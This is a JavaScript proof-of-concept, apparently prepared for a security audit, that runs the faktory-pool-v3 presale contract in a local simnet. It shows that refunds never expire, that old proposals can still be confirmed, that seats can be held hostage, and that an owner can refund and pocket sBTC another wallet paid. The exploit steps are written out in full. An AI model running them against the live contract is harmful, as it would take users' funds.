// PoC F1: tkn-pre-faktory-v3 has no pre-launch deadline and refund has no
// expiry gate. Runs the UNMODIFIED in-scope contract from
// ../repo/contracts/launch/tkn-pre-faktory-v3.clar (Rapha-btc/faktory-pool-v3
// @ bc2ed4e) in clarinet-sdk simnet (Clarity 7).
//
// Stand-ins deployed at the exact principals the contract references:
//  - SM3VDXK3WZZSA84XXFKAFAF15NNZX32CTSG82JFQ4.sbtc-token  (FT "sbtc-token",
//    SIP-010 transfer with tx-sender == sender, public faucet mint)
//  - SP3XXMS38VTAWTVPE5682XSBFXPTH7XCPEBTX8AN2.faktory-trait-v1 (sip-010-trait)
//  - SPV9K21TBFAK4KNRJXF5DFP8N7W46G4V9RCJDC22.prelaunch-faktory-trait-v1
//    (prelaunch-trait, subset: buy-up-to + refund signatures as in the dex trait)
//  - SP29D6YMDNAKN1P045T6Z817RTE1AC0JAA99WAX2B.agent-account-registry
//    (get-agent-account-info returns none: no agent accounts in this PoC; the
// 4-argument match in refund shows the real registry returns an optional)
// init-pre is called properly through a helper "dex" contract so this PoC is
// independent of the already-claimed buy-before-init finding.
import { initSimnet } from "@stacks/clarinet-sdk";
import { Cl, cvToString } from "@stacks/transactions";
import { readFileSync } from "node:fs";

const simnet = await initSimnet();
const accounts = simnet.getAccounts();
const deployer = accounts.get("deployer");
console.log("accounts:", [...accounts.entries()]);
console.log("burn height start:", simnet.burnBlockHeight);

function deploy(name, source, sender, clarityVersion = 7) {
  const r = simnet.deployContract(name, source, { clarityVersion }, sender);
  console.log(`deploy ${name} by ${sender}:`, cvToString(r.result));
  if (!cvToString(r.result).startsWith("(ok")) throw new Error("deploy failed " + name);
  return r;
}
function call(contract, fn, args, sender) {
  const r = simnet.callPublicFn(contract, fn, args, sender);
  console.log(`${fn} by ${sender.slice(0, 8)}.. ->`, cvToString(r.result));
  return r;
}
function read(contract, fn, args, sender) {
  const r = simnet.callReadOnlyFn(contract, fn, args, sender);
  console.log(`read ${fn} ->`, cvToString(r.result));
  return r;
}
function sbtcBalance(who) {
  const r = simnet.callReadOnlyFn(
    "SM3VDXK3WZZSA84XXFKAFAF15NNZX32CTSG82JFQ4.sbtc-token",
    "get-balance", [Cl.principal(who)], deployer);
  return cvToString(r.result);
}

// --- stand-ins -------------------------------------------------------------
deploy("faktory-trait-v1", `
(define-trait sip-010-trait
  (
    (transfer (uint principal principal (optional (buff 34))) (response bool uint))
    (get-name () (response (string-ascii 32) uint))
    (get-symbol () (response (string-ascii 32) uint))
    (get-decimals () (response uint uint))
    (get-balance (principal) (response uint uint))
    (get-total-supply () (response uint uint))
    (get-token-uri () (response (optional (string-utf8 256)) uint))
  )
)`, "SP3XXMS38VTAWTVPE5682XSBFXPTH7XCPEBTX8AN2");

deploy("prelaunch-faktory-trait-v1", `
(define-trait prelaunch-trait
  (
    (buy-up-to (uint (optional principal)) (response uint uint))
    (refund ((optional principal)) (response uint uint))
  )
)`, "SPV9K21TBFAK4KNRJXF5DFP8N7W46G4V9RCJDC22");

// sBTC: simnet preloads the real SM3VDXK3WZZSA84XXFKAFAF15NNZX32CTSG82JFQ4.sbtc-token
// with funded simnet accounts (verified: deploy -> Duplicate contract, get-balance ok).

deploy("agent-account-registry", `
(define-read-only (get-agent-account-info (account principal))
  (if false (some {owner: account}) none))
`, "SP29D6YMDNAKN1P045T6Z817RTE1AC0JAA99WAX2B");

// --- the real contract, unmodified -----------------------------------------
const preSource = readFileSync(
  new URL("../repo/contracts/launch/tkn-pre-faktory-v3.clar", import.meta.url), "utf8");
deploy("tkn-pre-faktory-v3", preSource, deployer);
const PRE = `${deployer}.tkn-pre-faktory-v3`;

// helper "dex" so init-pre sees contract-caller != tx-sender, tx-sender = deployer
deploy("dex-helper", `
(define-public (init (token principal))
  (contract-call? '${PRE} init-pre token "TKN"))
`, deployer);
call(`${deployer}.dex-helper`, "init", [Cl.principal(deployer)], deployer);

// --- 9 owners take 19 of 20 seats (7 + 5 + 1x7, the seat caps) -------------
const owners = [deployer,
  ...["wallet_1","wallet_2","wallet_3","wallet_4","wallet_5","wallet_6","wallet_7","wallet_8"]
    .map((n) => accounts.get(n))];
const plan = [7, 5, 1, 1, 1, 1, 1, 1, 1];
const PRICE = 69000;
owners.forEach((owner,i)=>console.log(`owner ${i} sBTC before:`, sbtcBalance(owner)));
owners.forEach((owner, i) => {
  const r = call(PRE, "buy-up-to", [Cl.uint(plan[i]), Cl.none()], owner);
  if (cvToString(r.result) !== `(ok u${plan[i]})`) throw new Error("buy failed " + i);
});
read(PRE, "get-contract-status", [], deployer);
console.log("pre sBTC balance:", sbtcBalance(PRE));

// hostage state is stable: no existing holder can take the 20th seat
// (caps reserve it for a 10th user who may never come)
console.log("existing 1-seat holder tries 20th seat:");
call(PRE, "buy-up-to", [Cl.uint(1), Cl.none()], owners[2]);
console.log("existing 7-seat holder tries 20th seat:");
call(PRE, "buy-up-to", [Cl.uint(1), Cl.none()], owners[0]);

// F2 setup: propose a new faktory1 now, confirm after 100k burn blocks
call(PRE, "propose-faktory1", [Cl.principal(owners[1])],
  "SMH8FRN30ERW1SX26NJTJCKTDR3H27NRJ6W75WQE");

// --- mine 100,000 burn blocks: no expiry transition exists ------------------
simnet.mineEmptyBurnBlocks(100000);
console.log("burn height after mining:", simnet.burnBlockHeight);
read(PRE, "get-contract-status", [], deployer);

// F2: proposal from 100,000 burn blocks ago still confirms (no expiry)
call(PRE, "confirm-faktory1", [], owners[1]);
read(PRE, "get-faktory-addresses", [], deployer);

// --- every holder refunds in full, at any height, forever -------------------
owners.forEach((owner, i) => {
  const r = call(PRE, "refund", [Cl.none()], owner);
  if (cvToString(r.result) !== `(ok u${plan[i]})`) throw new Error("refund failed " + i);
  console.log(`owner ${i} sBTC after refund:`, sbtcBalance(owner),
    `(paid ${PRICE * plan[i]})`);
});
read(PRE, "get-contract-status", [], deployer);
console.log("pre sBTC balance after refunds:", sbtcBalance(PRE));

// --- repeat: buy again after the "deadline" that never comes ----------------
const r2 = call(PRE, "buy-up-to", [Cl.uint(7), Cl.none()], owners[0]);
console.log("re-buy 7 seats after 100k burn blocks:", cvToString(r2.result));
call(PRE, "refund", [Cl.none()], owners[0]);

// --- secondary: payer != owner; owner refunds and pockets payer's sBTC ------
const payer = accounts.get("faucet");
const credited = owners[1];
console.log("payer sBTC before:", sbtcBalance(payer),
  "| credited owner sBTC before:", sbtcBalance(credited));
call(PRE, "buy-up-to", [Cl.uint(1), Cl.some(Cl.principal(credited))], payer);
console.log("payer sBTC after paying for owner's seat:", sbtcBalance(payer));
call(PRE, "refund", [Cl.none()], credited);
console.log("credited owner sBTC after refunding payer's seat:", sbtcBalance(credited),
  "| payer sBTC (never repaid):", sbtcBalance(payer));

// F3 (pre): direct sBTC transfer to the pre is stuck; no sweep exists
call("SM3VDXK3WZZSA84XXFKAFAF15NNZX32CTSG82JFQ4.sbtc-token", "transfer",
  [Cl.uint(1000), Cl.principal(payer), Cl.principal(PRE), Cl.none()], payer);
console.log("pre sBTC balance after direct 1000-sat transfer (stuck, no sweep):",
  sbtcBalance(PRE));

console.log("POC DONE: 19/20 seats held by 9 owners, 100000 burn blocks mined,",
  "no expiry, all refunds (ok) in full, re-buy ok, payer!=owner refund pocketed.");
